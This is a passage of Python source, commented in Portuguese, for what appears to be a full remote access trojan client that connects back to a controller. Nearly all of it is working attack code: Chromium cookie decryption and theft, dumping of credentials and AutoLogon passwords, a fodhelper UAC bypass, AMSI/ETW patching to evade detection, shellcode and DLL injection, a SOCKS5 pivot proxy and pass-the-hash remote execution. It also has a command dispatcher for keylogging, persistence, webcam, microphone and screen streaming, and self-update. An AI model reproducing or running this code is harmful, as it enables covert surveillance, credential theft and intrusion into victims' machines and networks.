            cookie_db =os .path .join (user_data_path ,item ,'Network','Cookies')
            if not os .path .exists (cookie_db ):
                cookie_db =os .path .join (user_data_path ,item ,'Cookies')
            if os .path .exists (cookie_db ):
                cookie_paths .append ((item ,cookie_db ))
    except Exception :
        pass 

    if not cookie_paths :
        return f"[-] {browser_name } Cookies: Nenhum perfil com Cookies encontrado"

    for profile_name ,cookie_db in cookie_paths :
        try :
            fd ,tmp =tempfile .mkstemp (suffix ='.db')
            os .close (fd )
            shutil .copy2 (cookie_db ,tmp )

            conn =sqlite3 .connect (tmp )
            cursor =conn .cursor ()
            cursor .execute (
            'SELECT host_key, name, encrypted_value, path FROM cookies '
            'ORDER BY host_key LIMIT 200'
            )

            for host ,name ,encrypted_val ,path in cursor .fetchall ():
                if encrypted_val :
                    try :
                        value =_decrypt_chromium_password (encrypted_val ,key )
                    except Exception :
                        value ="(encriptado)"
                    if value :
                        results .append (f"  {host :<35} {name :<25} {value [:50 ]}")

            conn .close ()
            os .remove (tmp )
        except Exception :
            pass 

    if not results :
        return f"[-] {browser_name } Cookies: Nenhum cookie encontrado"

    header =f"  {'HOST':<35} {'NOME':<25} {'VALOR'}"
    separator ="  "+"-"*80 
    output =[f"[+] {browser_name } Cookies ({len (results )} entradas):","",header ,separator ]
    output .extend (results [:100 ])
    if len (results )>100 :
        output .append (f"  ... e mais {len (results )-100 } cookies")
    return "\n".join (output )

def harvest_cookies ():
    if not IS_WINDOWS :
        return "[-] Cookie extraction: so disponivel no Windows"

    results =[]
    browsers ={
    "Chrome":os .path .join (os .getenv ('LOCALAPPDATA',''),'Google','Chrome','User Data'),
    "Edge":os .path .join (os .getenv ('LOCALAPPDATA',''),'Microsoft','Edge','User Data'),
    "Brave":os .path .join (os .getenv ('LOCALAPPDATA',''),'BraveSoftware','Brave-Browser','User Data'),
    "Opera":os .path .join (os .getenv ('APPDATA',''),'Opera Software','Opera Stable'),
    }

    for name ,path in browsers .items ():
        if os .path .exists (path ):
            results .append (_harvest_chromium_cookies (name ,path ))
        else :
            results .append (f"[-] {name }: nao instalado")

    return "\n\n".join (results )

def check_privesc ():
    if not IS_WINDOWS :
        return "[-] Privesc checker: so disponivel no Windows (por enquanto)"

    findings =[]
    findings .append ("[+] PRIVILEGE ESCALATION CHECKER")
    findings .append ("="*60 )

    try :
        is_admin =ctypes .windll .shell32 .IsUserAnAdmin ()
        findings .append (f"\n[1] Privilegio atual: {'ADMIN'if is_admin else 'USUARIO COMUM'}")
    except Exception :
        findings .append ("\n[1] Privilegio atual: desconhecido")

    findings .append ("\n[2] Unquoted Service Paths:")
    try :
        result =subprocess .run (
        ['wmic','service','get','name,displayname,pathname,startmode'],
        capture_output =True ,text =True ,timeout =30 
        )
        unquoted =[]
        for line in result .stdout .splitlines ():
            if 'C:\\'in line and '"'not in line and 'system32'not in line .lower ():
                parts =line .strip ()
                if ' 'in parts :
                    unquoted .append (f"    [!] {parts [:100 ]}")
        if unquoted :
            findings .extend (unquoted [:10 ])
        else :
            findings .append ("    [-] Nenhum encontrado")
    except Exception :
        findings .append ("    [-] Erro ao checar")

    findings .append ("\n[3] AlwaysInstallElevated:")
    try :
        hklm =subprocess .run (
        ['reg','query','HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer',
        '/v','AlwaysInstallElevated'],
        capture_output =True ,text =True ,timeout =10 
        )
        hkcu =subprocess .run (
        ['reg','query','HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer',
        '/v','AlwaysInstallElevated'],
        capture_output =True ,text =True ,timeout =10 
        )
        if '0x1'in hklm .stdout and '0x1'in hkcu .stdout :
            findings .append ("    [!!!] VULNERAVEL - AlwaysInstallElevated habilitado em HKLM e HKCU!")
            findings .append ("    [!] Pode instalar .msi como SYSTEM")
        else :
            findings .append ("    [-] Nao vulneravel")
    except Exception :
        findings .append ("    [-] Erro ao checar")

    findings .append ("\n[4] Servicos com permissoes modificaveis:")
    try :
        result =subprocess .run (
        ['sc','query','state=','all'],
        capture_output =True ,text =True ,timeout =30 
        )
        services =[]
        for line in result .stdout .splitlines ():
            if 'SERVICE_NAME'in line :
                svc =line .split (':')[-1 ].strip ()
                services .append (svc )

        writable =[]
        for svc in services [:50 ]:
            try :
                sdl =subprocess .run (
                ['sc','sdshow',svc ],
                capture_output =True ,text =True ,timeout =5 
                )
                if sdl .returncode ==0 :
                    sd =sdl .stdout .strip ()
                    if 'WD'in sd or 'WO'in sd or '(A;;RPWP'in sd :
                        writable .append (f"    [!] {svc }")
            except Exception :
                pass 

        if writable :
            findings .extend (writable [:10 ])
        else :
            findings .append ("    [-] Nenhum servico com permissoes fracas encontrado")
    except Exception :
        findings .append ("    [-] Erro ao checar")

    findings .append ("\n[5] Scheduled Tasks com binarios graviveis:")
    try :
        result =subprocess .run (
        ['schtasks','/query','/fo','CSV','/v','/nh'],
        capture_output =True ,text =True ,timeout =30 
        )
        vuln_tasks =[]
        for line in result .stdout .splitlines ():
            parts =line .split (',')
            if len (parts )>8 :
                task_path =parts [8 ].strip ('"').strip ()
                if task_path and os .path .exists (task_path ):
                    if os .access (task_path ,os .W_OK ):
                        vuln_tasks .append (f"    [!] {parts [1 ].strip ('\"')}: {task_path }")
        if vuln_tasks :
            findings .extend (vuln_tasks [:10 ])
        else :
            findings .append ("    [-] Nenhuma task vulneravel")
    except Exception :
        findings .append ("    [-] Erro ao checar")

    findings .append ("\n[6] Credenciais em variaveis de ambiente:")
    sensitive_keys =['password','passwd','pwd','secret','api_key','apikey','token']
    found_env =[]
    for key ,val in os .environ .items ():
        if any (s in key .lower ()for s in sensitive_keys ):
            found_env .append (f"    [!] {key } = {val [:50 ]}")
    if found_env :
        findings .extend (found_env )
    else :
        findings .append ("    [-] Nenhuma credencial em env vars")

    findings .append ("\n[7] Token Privileges perigosos:")
    try :
        result =subprocess .run (
        ['whoami','/priv'],
        capture_output =True ,text =True ,timeout =10 
        )
        dangerous =['SeImpersonatePrivilege','SeAssignPrimaryTokenPrivilege',
        'SeTcbPrivilege','SeBackupPrivilege','SeRestorePrivilege',
        'SeDebugPrivilege','SeTakeOwnershipPrivilege','SeLoadDriverPrivilege']
        found_privs =[]
        for line in result .stdout .splitlines ():
            for priv in dangerous :
                if priv in line and 'Enabled'in line :
                    found_privs .append (f"    [!!!] {priv } - HABILITADO")
        if found_privs :
            findings .extend (found_privs )
        else :
            findings .append ("    [-] Nenhum privilege perigoso habilitado")
    except Exception :
        findings .append ("    [-] Erro ao checar")

    findings .append ("\n[8] AutoLogon Credentials:")
    try :
        result =subprocess .run (
        ['reg','query',r'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'],
        capture_output =True ,text =True ,timeout =10 
        )
        for key in ['DefaultUserName','DefaultPassword','DefaultDomainName','AutoAdminLogon']:
            for line in result .stdout .splitlines ():
                if key in line :
                    findings .append (f"    [!] {line .strip ()}")
    except Exception :
        findings .append ("    [-] Erro ao checar")

    return "\n".join (findings )

def uac_bypass_fodhelper (c ,command ):
    if not IS_WINDOWS :
        c .send (b"[-] UAC Bypass: so disponivel no Windows\n\n")
        return 

    try :
        is_admin =ctypes .windll .shell32 .IsUserAnAdmin ()
        if is_admin :
            c .send (b"[!] Ja esta rodando como admin, UAC bypass nao necessario\n\n")
            return 

        key_path =r"Software\Classes\ms-settings\Shell\Open\command"

        key =winreg .CreateKey (winreg .HKEY_CURRENT_USER ,key_path )
        winreg .SetValueEx (key ,'',0 ,winreg .REG_SZ ,command )
        winreg .SetValueEx (key ,'DelegateExecute',0 ,winreg .REG_SZ ,'')
        winreg .CloseKey (key )

        subprocess .Popen (
        'fodhelper.exe',
        shell =True ,
        stdout =subprocess .DEVNULL ,
        stderr =subprocess .DEVNULL 
        )

        sleep (3 )

        try :
            winreg .DeleteKey (winreg .HKEY_CURRENT_USER ,key_path )
            winreg .DeleteKey (winreg .HKEY_CURRENT_USER ,r"Software\Classes\ms-settings\Shell\Open")
            winreg .DeleteKey (winreg .HKEY_CURRENT_USER ,r"Software\Classes\ms-settings\Shell")
            winreg .DeleteKey (winreg .HKEY_CURRENT_USER ,r"Software\Classes\ms-settings")
        except Exception :
            pass 

        c .send (f"[+] UAC Bypass executado via fodhelper\n[!] Comando: {command }\n\n".encode ())

    except Exception as e :
        c .send (f"[-] UAC Bypass erro: {e }\n\n".encode ())

def amsi_bypass (c ):
    if not IS_WINDOWS :
        c .send (b"[-] AMSI Bypass: so disponivel no Windows\n\n")
        return 

    results =[]

    try :
        amsi =ctypes .windll .LoadLibrary ("amsi.dll")
        asb_addr =ctypes .windll .kernel32 .GetProcAddress (
        ctypes .windll .kernel32 .GetModuleHandleA (b"amsi.dll"),
        b"AmsiScanBuffer"
        )

        if asb_addr :
            patch =b'\xB8\x57\x00\x07\x80\xC3'
            old_protect =ctypes .c_ulong (0 )
            ctypes .windll .kernel32 .VirtualProtect (
            ctypes .c_void_p (asb_addr ),
            len (patch ),
            0x40 ,
            ctypes .byref (old_protect )
            )
            ctypes .memmove (ctypes .c_void_p (asb_addr ),patch ,len (patch ))
            ctypes .windll .kernel32 .VirtualProtect (
            ctypes .c_void_p (asb_addr ),
            len (patch ),
            old_protect .value ,
            ctypes .byref (old_protect )
            )
            results .append ("[+] AMSI: AmsiScanBuffer patcheado com sucesso")
        else :
            results .append ("[-] AMSI: AmsiScanBuffer nao encontrado")
    except Exception as e :
        results .append (f"[-] AMSI patch erro: {e }")

    try :
        ntdll =ctypes .windll .ntdll 
        etw_addr =ctypes .windll .kernel32 .GetProcAddress (
        ctypes .windll .kernel32 .GetModuleHandleA (b"ntdll.dll"),
        b"EtwEventWrite"
        )

        if etw_addr :
            patch =b'\xC3'
            old_protect =ctypes .c_ulong (0 )
            ctypes .windll .kernel32 .VirtualProtect (
            ctypes .c_void_p (etw_addr ),
            len (patch ),
            0x40 ,
            ctypes .byref (old_protect )
            )
            ctypes .memmove (ctypes .c_void_p (etw_addr ),patch ,len (patch ))
            ctypes .windll .kernel32 .VirtualProtect (
            ctypes .c_void_p (etw_addr ),
            len (patch ),
            old_protect .value ,
            ctypes .byref (old_protect )
            )
            results .append ("[+] ETW: EtwEventWrite patcheado com sucesso")
        else :
            results .append ("[-] ETW: EtwEventWrite nao encontrado")
    except Exception as e :
        results .append (f"[-] ETW patch erro: {e }")

    c .send (("\n".join (results )+"\n\n").encode ())

def inject_shellcode (c ,pid ,shellcode_b64 ):
    if not IS_WINDOWS :
        c .send (b"[-] Injection: so disponivel no Windows\n\n")
        return 

    try :
        shellcode =base64 .b64decode (shellcode_b64 )

        PROCESS_ALL_ACCESS =0x001F0FFF 
        MEM_COMMIT =0x1000 
        MEM_RESERVE =0x2000 
        PAGE_EXECUTE_READWRITE =0x40 

        kernel32 =ctypes .windll .kernel32 

        h_process =kernel32 .OpenProcess (PROCESS_ALL_ACCESS ,False ,int (pid ))
        if not h_process :
            c .send (f"[-] Falha ao abrir processo PID {pid } (erro: {kernel32 .GetLastError ()})\n\n".encode ())
            return 

        addr =kernel32 .VirtualAllocEx (
        h_process ,0 ,len (shellcode ),MEM_COMMIT |MEM_RESERVE ,PAGE_EXECUTE_READWRITE 
        )
        if not addr :
            kernel32 .CloseHandle (h_process )
            c .send (b"[-] VirtualAllocEx falhou\n\n")
            return 

        written =ctypes .c_size_t (0 )
        kernel32 .WriteProcessMemory (
        h_process ,addr ,shellcode ,len (shellcode ),ctypes .byref (written )
        )

        thread_id =ctypes .c_ulong (0 )
        h_thread =kernel32 .CreateRemoteThread (
        h_process ,None ,0 ,addr ,None ,0 ,ctypes .byref (thread_id )
        )

        if h_thread :
            c .send (f"[+] Shellcode injetado com sucesso!\n[!] PID: {pid }\n[!] Addr: {hex (addr )}\n[!] Thread ID: {thread_id .value }\n\n".encode ())
            kernel32 .CloseHandle (h_thread )
        else :
            c .send (f"[-] CreateRemoteThread falhou (erro: {kernel32 .GetLastError ()})\n\n".encode ())

        kernel32 .CloseHandle (h_process )

    except Exception as e :
        c .send (f"[-] Injection erro: {e }\n\n".encode ())

def inject_dll (c ,pid ,dll_path ):
    if not IS_WINDOWS :
        c .send (b"[-] DLL Injection: so disponivel no Windows\n\n")
        return 

    try :
        PROCESS_ALL_ACCESS =0x001F0FFF 
        MEM_COMMIT =0x1000 
        MEM_RESERVE =0x2000 
        PAGE_READWRITE =0x04 

        kernel32 =ctypes .windll .kernel32 

        dll_path_bytes =dll_path .encode ('utf-8')+b'\x00'

        h_process =kernel32 .OpenProcess (PROCESS_ALL_ACCESS ,False ,int (pid ))
        if not h_process :
            c .send (f"[-] Falha ao abrir processo PID {pid }\n\n".encode ())
            return 

        addr =kernel32 .VirtualAllocEx (
        h_process ,0 ,len (dll_path_bytes ),MEM_COMMIT |MEM_RESERVE ,PAGE_READWRITE 
        )

        written =ctypes .c_size_t (0 )
        kernel32 .WriteProcessMemory (
        h_process ,addr ,dll_path_bytes ,len (dll_path_bytes ),ctypes .byref (written )
        )

        h_kernel32 =kernel32 .GetModuleHandleA (b"kernel32.dll")
        load_lib_addr =kernel32 .GetProcAddress (h_kernel32 ,b"LoadLibraryA")

        thread_id =ctypes .c_ulong (0 )
        h_thread =kernel32 .CreateRemoteThread (
        h_process ,None ,0 ,load_lib_addr ,addr ,0 ,ctypes .byref (thread_id )
        )

        if h_thread :
            c .send (f"[+] DLL injetada com sucesso!\n[!] PID: {pid }\n[!] DLL: {dll_path }\n[!] Thread ID: {thread_id .value }\n\n".encode ())
            kernel32 .CloseHandle (h_thread )
        else :
            c .send (f"[-] DLL Injection falhou\n\n".encode ())

        kernel32 .CloseHandle (h_process )

    except Exception as e :
        c .send (f"[-] DLL Injection erro: {e }\n\n".encode ())

def _handle_socks5_client (client_sock ,c ,send_lock ):
    """Handle a single SOCKS5 client connection"""
    try :

        data =client_sock .recv (256 )
        if not data or data [0 ]!=0x05 :
            client_sock .close ()
            return 
        client_sock .send (b'\x05\x00')

        data =client_sock .recv (256 )
        if not data or len (data )<7 :
            client_sock .close ()
            return 

        cmd =data [1 ]
        atype =data [3 ]

        if cmd !=0x01 :
            client_sock .send (b'\x05\x07\x00\x01'+b'\x00'*6 )
            client_sock .close ()
            return 

        if atype ==0x01 :
            dst_addr =socket .inet_ntoa (data [4 :8 ])
            dst_port =struct .unpack ('>H',data [8 :10 ])[0 ]
        elif atype ==0x03 :
            addr_len =data [4 ]
            dst_addr =data [5 :5 +addr_len ].decode ()
            dst_port =struct .unpack ('>H',data [5 +addr_len :7 +addr_len ])[0 ]
        elif atype ==0x04 :
            dst_addr =socket .inet_ntop (socket .AF_INET6 ,data [4 :20 ])
            dst_port =struct .unpack ('>H',data [20 :22 ])[0 ]
        else :
            client_sock .send (b'\x05\x08\x00\x01'+b'\x00'*6 )
            client_sock .close ()
            return 

        try :
            remote =socket .socket (socket .AF_INET ,socket .SOCK_STREAM )
            remote .settimeout (10 )
            remote .connect ((dst_addr ,dst_port ))

            reply =b'\x05\x00\x00\x01'
            reply +=socket .inet_aton ('0.0.0.0')+struct .pack ('>H',0 )
            client_sock .send (reply )

            def relay (src ,dst ):
                try :
                    while True :
                        d =src .recv (4096 )
                        if not d :
                            break 
                        dst .sendall (d )
                except Exception :
                    pass 
                try :
                    dst .close ()
                except Exception :
                    pass 

            t1 =threading .Thread (target =relay ,args =(client_sock ,remote ),daemon =True )
            t2 =threading .Thread (target =relay ,args =(remote ,client_sock ),daemon =True )
            t1 .start ()
            t2 .start ()
            t1 .join ()
            t2 .join ()

        except Exception :
            client_sock .send (b'\x05\x05\x00\x01'+b'\x00'*6 )
            client_sock .close ()

    except Exception :
        pass 

def start_socks5_proxy (c ,bind_port =1080 ):
    global socks_running 

    try :
        socks_running =True 
        server =socket .socket (socket .AF_INET ,socket .SOCK_STREAM )
        server .setsockopt (socket .SOL_SOCKET ,socket .SO_REUSEADDR ,1 )
        server .bind (('0.0.0.0',int (bind_port )))
        server .listen (20 )
        server .settimeout (1 )

        c .send (f"[+] SOCKS5 proxy ativo em 0.0.0.0:{bind_port }\n\n".encode ())

        send_lock =threading .Lock ()

        while socks_running :
            try :
                client_sock ,addr =server .accept ()
                t =threading .Thread (
                target =_handle_socks5_client ,
                args =(client_sock ,c ,send_lock ),
                daemon =True 
                )
                t .start ()
            except socket .timeout :
                continue 
            except Exception :
                break 

        server .close ()
        c .send (b"[+] SOCKS5 proxy parado\n\n")

    except Exception as e :
        c .send (f"[-] SOCKS5 erro: {e }\n\n".encode ())
    finally :
        socks_running =False 

def stop_socks5 ():
    global socks_running 
    socks_running =False 

def pass_the_hash (c ,target_ip ,username ,ntlm_hash ,command ="whoami"):
    if not IS_WINDOWS :
        c .send (b"[-] PTH: so disponivel no Windows\n\n")
        return 

    try :
        from impacket .smbconnection import SMBConnection 
        from impacket .dcerpc .v5 import transport ,srvs ,scmr 

        c .send (f"[!] Tentando PTH: {username }@{target_ip } ...\n".encode ())

        lm_hash ='00'*16 
        nt_hash =ntlm_hash 

        smb =SMBConnection (target_ip ,target_ip ,sess_port =445 ,timeout =10 )

        domain =''
        if '\\'in username :
            domain ,username =username .split ('\\',1 )

        smb .login (username ,'',domain ,lm_hash ,nt_hash )

        c .send (f"[+] Autenticacao PTH bem sucedida!\n[!] Alvo: {target_ip }\n[!] User: {username }\n".encode ())

        try :
            rpctransport =transport .SMBTransport (
            target_ip ,445 ,r'\svcctl',smb_connection =smb 
            )
            dce =rpctransport .get_dce_rpc ()
            dce .connect ()
            dce .bind (scmr .MSRPC_UUID_SCMR )

            resp =scmr .hROpenSCManagerW (dce )
            scHandle =resp ['lpScHandle']

            svc_name =f'svc_{os .urandom (4 ).hex ()}'
            cmd_str =f'cmd.exe /c {command } > C:\\Windows\\Temp\\{svc_name }.txt 2>&1'

            try :
                resp =scmr .hRCreateServiceW (
                dce ,scHandle ,svc_name ,svc_name ,
                lpBinaryPathName =cmd_str ,
                dwStartType =scmr .SERVICE_DEMAND_START 
                )
                service =resp ['lpServiceHandle']
                try :
                    scmr .hRStartServiceW (dce ,service )
                except Exception :
                    pass 
                sleep (2 )
                scmr .hRDeleteService (dce ,service )
                scmr .hRCloseServiceHandle (dce ,service )

                output_path =f'C:\\Windows\\Temp\\{svc_name }.txt'
                tid =smb .connectTree ('C$')
                fid =smb .openFile (tid ,f'Windows\\Temp\\{svc_name }.txt')
                output =smb .readFile (tid ,fid )
                smb .closeFile (tid ,fid )
                smb .deleteFile ('C$',f'Windows\\Temp\\{svc_name }.txt')

                c .send (f"[+] Output do comando:\n{output .decode ('utf-8',errors ='ignore')}\n\n".encode ())

            except Exception as e :
                c .send (f"[-] Execucao remota falhou: {e }\n[!] Mas autenticacao PTH funcionou!\n\n".encode ())

        except Exception as e :
            c .send (f"[!] Autenticado, mas execucao remota falhou: {e }\n\n".encode ())

        smb .close ()

    except ImportError :

        try :
            cmd_str =f'net use \\\\{target_ip }\\IPC$ /user:{username } ""'
            c .send (f"[!] impacket nao disponivel, tentando net use...\n".encode ())
            result =subprocess .run (cmd_str ,shell =True ,capture_output =True ,text =True ,timeout =15 )
            c .send (f"{result .stdout }\n{result .stderr }\n\n".encode ())
        except Exception as e :
            c .send (f"[-] PTH erro (sem impacket): {e }\n\n".encode ())

    except Exception as e :
        c .send (f"[-] PTH erro: {e }\n\n".encode ())

def connect (ip ,port ):
    try :
        raw =socket .socket (socket .AF_INET ,socket .SOCK_STREAM )
        raw .connect ((ip ,port ))

        c =AESSocket (raw )
        c .handshake_client ()

        c .settimeout (10 )
        srv_token =c .recv (1024 )
        srv_expected =hmac .new (AUTH_SECRET ,c ._shared +b"server","sha256").digest ()
        if not hmac .compare_digest (srv_token ,srv_expected ):
            raise ValueError ("Falha na autenticacao PSK do servidor")
        cli_token =hmac .new (AUTH_SECRET ,c ._shared +b"client","sha256").digest ()
        c .send (cli_token )
        c .settimeout (None )

        hostname =socket .gethostname ()
        username =os .getlogin ()
        os_type ="Windows"if IS_WINDOWS else "Linux"
        c .send (f"[HELLO]{hostname }|{os_type }|{username }[/HELLO]".encode ())
        return c 
    except Exception as e :
        print (f'[!] Erro de conexão: {e }')

def listen (c ):
    global buffer_auto_send_pending 
    try :
        while True :
            if buffer_auto_send_pending :
                data =get_keylog_data ()
                c .send (f"[AUTO-SEND]{data }\n[AUTO-SEND]\n\n".encode ())
                buffer_auto_send_pending =False 

            c .settimeout (0.5 )

            try :
                data =c .recv (1024 ).decode ().strip ()
                if data =="/exit":
                    return 
                else :
                    cmd (c ,data )

            except socket .timeout :
                continue 

    except Exception as e :
        print (f'[!] Erro de função de escuta: {e }')

def cmd (c ,data ):
    try :
        if data .startswith ("cd "):
            os .chdir (data [3 :].strip ())
            c .send (b"[!] Diretorio Mudado\n\n")
            return 

        elif data =="/persistence status":
            if check_persistence ():
                if IS_WINDOWS :
                    c .send (f"[+] Status de Persistencia:\n[!] Path: {sys .executable }\n\t[!] Registry Key: {REGISTRY_KEY_PATH }\n\t[!] Name: {PROGRAM_NAME }\n\n".encode ())
                else :
                    c .send (f"[+] Status de Persistencia:\n[!] Metodo: crontab @reboot\n\t[!] Name: {PROGRAM_NAME }\n\n".encode ())
                return 
            else :
                c .send (b"[-] Status de Persistencia: FAIL\n\n")
                return 

        elif data =="/persistence setup":
            setup_persistence ()
            c .send (b"[+] Done\n\n")
            return

        elif data =="/persistence remove":
            result =remove_persistence ()
            c .send (result .encode ()+b"\n\n")
            return

        elif data =="/keylog start":
            response =start_keylogger ()
            c .send (response .encode ()+b"\n\n")
            return 

        elif data =="/keylog stop":
            response =stop_keylogger ()
            c .send (response .encode ()+b"\n\n")
            return 

        elif data =="/keylog dump":
            response =get_keylog_data ()
            c .send (response .encode ()+b"\n\n")
            return 

        elif data =="/keylog status":
            status ="[!] Rodando"if keylogger_active else "[!] Parado"
            buffer_size =len (keylog_buffer )
            response =f"[!] Keylogger Status: {status }\n[!] Buffer: {buffer_size } keys"
            c .send (response .encode ()+b"\n\n")
            return 

        elif data .startswith ("/download "):
            filepath =data [10 :].strip ()
            c .send (b"[!] Preparando arquivo para download ...")

            result =download_file (filepath )

            if result ['success']:
                info =(
                f"[+] Arquivo pronto para download\n"
                f"[!] Filename: {result ['filename']}\n"
                f"[!] Tamanho: {result ['size']} bytes ({result ['compressed_size']} comprimido)\n"
                f"[!] SHA256: {result ['sha256']}\n"
                f"[FILE_START]\n"
                )
                c .send (info .encode ())
                c .send (result ['data'].encode ())
                c .send (b"\n[FILE_END]\n\n")

            else :
                c .send (f"[-] Download falhou: {result ['error']}\n\n".encode ())
            return 

        elif data .startswith ("/upload "):
            _up_parts =data [8 :].strip ().rsplit ('|',1 )
            filepath =_up_parts [0 ]
            sha256_expected =_up_parts [1 ]if len (_up_parts )>1 else None 
            c .send (b"[!] Pronto para receber o arquivo.\n")

            c .settimeout (30 )
            file_data =b""

            while True :
                chunk =c .recv (4096 )
                if not chunk :
                    break 

                file_data +=chunk 

                if b"[UPLOAD_END]"in file_data :
                    break 

            file_base64 =file_data .split (b"[UPLOAD_END]")[0 ].decode ('utf-8').strip ()

            result =upload_file (filepath ,file_base64 ,sha256_expected =sha256_expected )

            if result ['success']:
                response =(
                f"[+] Arquivo enviado com sucesso\n"
                f"[!] Pasta: {result ['filepath']}\n"
                )
                c .send (response .encode ()+b"\n")

            else :
                c .send (f"[-] Falha ao enviar o arquivo: {result ['error']}\n\n".encode ())
            return 

        elif data =="/sysinfo":
            response =system_enum ()
            c .send (response .encode ()+b"\n\n")
            return 

        elif data =="/ps":
            response =list_processes ()
            c .send (response .encode ()+b"\n\n")
            return 

        elif data =="/av":
            c .send (b"[!] Escaneando AV/EDR ...\n")
            response =detect_av_edr ()
            c .send (response .encode ()+b"\n\n")
            return 

        elif data =="/screenshot":
            c .send (b"[!] Capturando screenshot ...\n")
            result =take_screenshot ()

            if result ['success']:
                info =(
                f"[+] Screenshot capturado\n"
                f"[!] Tamanho: {result ['size']} bytes\n"
                f"[FILE_START]\n"
                )
                c .send (info .encode ())
                c .send (result ['data'].encode ())
                c .send (b"\n[FILE_END]\n\n")
            else :
                c .send (f"[-] Screenshot falhou: {result ['error']}\n\n".encode ())
            return 

        elif data =="/creds":
            c .send (b"[!] Coletando credenciais ...\n")
            response =harvest_credentials ()
            c .send (response .encode ()+b"\n\n")
            return 

        elif data =="/mic start":
            start_mic_stream (c )
            return 

        elif data .startswith ("/screenstream start"):
            loopback =_find_loopback_device ()
            audio_rate =loopback ['rate']if loopback else 0
            audio_channels =loopback ['channels']if loopback else 0

            TARGET_FPS =60
            FRAME_TIME =1.0 /TARGET_FPS

            c .send (f"[STREAM_READY]{TARGET_FPS }|{audio_rate }|{audio_channels }[/STREAM_READY]".encode ())

            audio_stop =threading .Event ()
            send_lock =threading .Lock ()

            try :
                import mss
                import time as _time
                from PIL import Image

                if loopback :
                    audio_thread =threading .Thread (
                    target =_stream_system_audio ,
                    args =(c ,loopback ,audio_stop ,send_lock ),
                    daemon =True
                    )
                    audio_thread .start ()

                with mss .mss ()as sct :
                    monitor =sct .monitors [0 ]

                    while True :
                        t0 =_time .perf_counter ()

                        c .settimeout (0.001 )
                        try :
                            stop_cmd =c .recv (1024 ).decode ().strip ()
                            if stop_cmd =="/screenstream stop":
                                audio_stop .set ()
                                with send_lock :
                                    c .send (b'S')
                                break
                        except (socket .timeout ,Exception ):
                            pass

                        screenshot =sct .grab (monitor )
                        img =Image .frombytes ("RGB",screenshot .size ,screenshot .bgra ,"raw","BGRX")
                        img =img .resize ((img .width //2 ,img .height //2 ),Image .NEAREST )

                        buf =BytesIO ()
                        img .save (buf ,format ="JPEG",quality =50 )
                        jpg =buf .getvalue ()
                        buf .close ()

                        with send_lock :
                            c .send (b'V'+jpg )

                        elapsed =_time .perf_counter ()-t0
                        remaining =FRAME_TIME -elapsed
                        if remaining >0 :
                            _time .sleep (remaining )

            except ImportError :
                audio_stop .set ()
                c .send (b'S')
                c .send (b"[-] mss ou Pillow nao instalado\n\n")
            except Exception as e :
                audio_stop .set ()
                c .send (b'S')
                c .send (f"[-] Stream erro: {e }\n\n".encode ())
            return

        elif data .startswith ("/local_scan "):
            parts =data .split ()
            if len (parts )==2 :
                base_ip =parts [1 ].rstrip ('.')
                scan_thread =threading .Thread (target =tcp_scanner ,args =(base_ip ,c ))
                scan_thread .daemon =True 
                scan_thread .start ()
            else :
                c .send (b"[-] Use: /local_scan <ex:192.168.1>\n\n")
            return 

        elif data =="/clipboard start":
            clip_thread =threading .Thread (target =start_clipboard_monitor ,args =(c ,),daemon =True )
            clip_thread .start ()
            return 

        elif data =="/clipboard stop":
            stop_clipboard_monitor ()
            c .send (b"[+] Clipboard monitor parado\n\n")
            return 

        elif data =="/webcam snap":
            capture_webcam (c )
            return 

        elif data =="/webcam stream":
            stream_webcam (c )
            return 

        elif data =="/cookies":
            c .send (b"[!] Extraindo cookies ...\n")
            response =harvest_cookies ()
            c .send (response .encode ()+b"\n\n")
            return 

        elif data =="/privesc":
            c .send (b"[!] Checando vetores de escalacao ...\n")
            response =check_privesc ()
            c .send (response .encode ()+b"\n\n")
            return 

        elif data .startswith ("/uac "):
            cmd_to_run =data [5 :].strip ()
            uac_bypass_fodhelper (c ,cmd_to_run )
            return 

        elif data =="/amsi":
            amsi_bypass (c )
            return 

        elif data .startswith ("/inject "):
            parts =data .split (" ",2 )
            if len (parts )==3 :
                inject_shellcode (c ,parts [1 ],parts [2 ])
            else :
                c .send (b"[-] Use: /inject <pid> <shellcode_base64>\n\n")
            return 

        elif data .startswith ("/inject_dll "):
            parts =data .split (" ",2 )
            if len (parts )==3 :
                inject_dll (c ,parts [1 ],parts [2 ])
            else :
                c .send (b"[-] Use: /inject_dll <pid> <dll_path>\n\n")
            return 

        elif data .startswith ("/socks start"):
            parts =data .split ()
            port =parts [2 ]if len (parts )>=3 else "1080"
            socks_thread =threading .Thread (target =start_socks5_proxy ,args =(c ,port ),daemon =True )
            socks_thread .start ()
            return 

        elif data =="/socks stop":
            stop_socks5 ()
            c .send (b"[+] SOCKS5 proxy parando ...\n\n")
            return 

        elif data =="/heartbeat":
            c .send (b"[HEARTBEAT_ACK]\n\n")
            return 

        elif data .startswith ("/pth "):

            parts =data .split (" ",4 )
            if len (parts )>=4 :
                target =parts [1 ]
                user =parts [2 ]
                nt_hash =parts [3 ]
                cmd_exec =parts [4 ]if len (parts )==5 else "whoami"
                pass_the_hash (c ,target ,user ,nt_hash ,cmd_exec )
            else :
                c .send (b"[-] Use: /pth <target_ip> <user> <ntlm_hash> [command]\n\n")
            return 

        elif data .startswith ("/update "):
            sha256_expected =data .split (" ",1 )[1 ].strip ()
            update_buf =b""
            c .settimeout (60 )
            try :
                while True :
                    chunk =c .recv (4096 )
                    if not chunk :
                        break 
                    update_buf +=chunk 
                    if b"\n[UPDATE_END]\n"in update_buf :
                        break 
            except Exception :
                pass 
            c .settimeout (None )

            b64_part =update_buf .split (b"\n[UPDATE_END]")[0 ].strip ()
            try :
                new_code =zlib .decompress (base64 .b64decode (b64_part ))
            except Exception as e :
                c .send (f"[-] Erro ao decodificar update: {e }".encode ())
                return 

            if hashlib .sha256 (new_code ).hexdigest ()!=sha256_expected :
                c .send (b"[-] Hash mismatch - update rejeitado")
                return 

            script_path =os .path .abspath (__file__ )
            script_dir =os .path .dirname (script_path )
            tmp_path =script_path +".new"

            try :
                with open (tmp_path ,'wb')as _f :
                    _f .write (new_code )
            except Exception as e :
                c .send (f"[-] Erro ao gravar arquivo: {e }".encode ())
                return 

            c .send (b"[+] Update recebido - reiniciando em 2 segundos...")

            pythonw =os .path .join (os .path .dirname (sys .executable ),'pythonw.exe')
            launcher =pythonw if os .path .exists (pythonw )else sys .executable

            persist_dst =os .path .join (
